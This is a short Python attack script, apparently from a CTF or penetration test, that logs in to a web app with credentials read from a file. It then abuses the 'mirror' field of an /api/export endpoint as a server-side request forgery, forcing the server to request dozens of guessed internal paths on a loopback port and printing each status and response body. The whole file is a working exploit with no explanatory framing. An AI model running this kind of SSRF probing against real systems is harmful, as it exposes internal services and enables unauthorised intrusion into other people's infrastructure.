from h import S, txt
import json
s=S(); u,p=open("cred.txt").read().split(); s.post("/login",{"username":u,"password":p})
def ssrf(url):
    st,hd,bd=s.req("POST","/api/export",json.dumps({"mirror":url}),{"Content-Type":"application/json"})
    return json.loads(txt(bd))
cands = ["/render","/api/render","/check","/api/check","/safe","/api/safe","/validate","/api/validate",
         "/url","/api/url","/check_url","/api/check_url","/scan","/api/scan","/preview","/api/preview",
         "/fetch","/api/fetch","/proxy","/api/proxy","/mirror","/api/mirror","/sync","/api/sync",
         "/report","/api/report","/pdf","/api/pdf","/html","/api/html","/snapshot","/api/snapshot",
         "/v1/check","/v1/health","/api/v1/health","/api/v1/check","/internal/health","/healthz","/ready"]
for c in cands:
    r=ssrf("http://127.1:8081"+c); m=r.get("mirror_result",{})
    b=m.get("body","")
    print(c,"|",m.get("status"),"|",(b[:200].replace("\n"," ") if b else m.get("error","")[:100]))
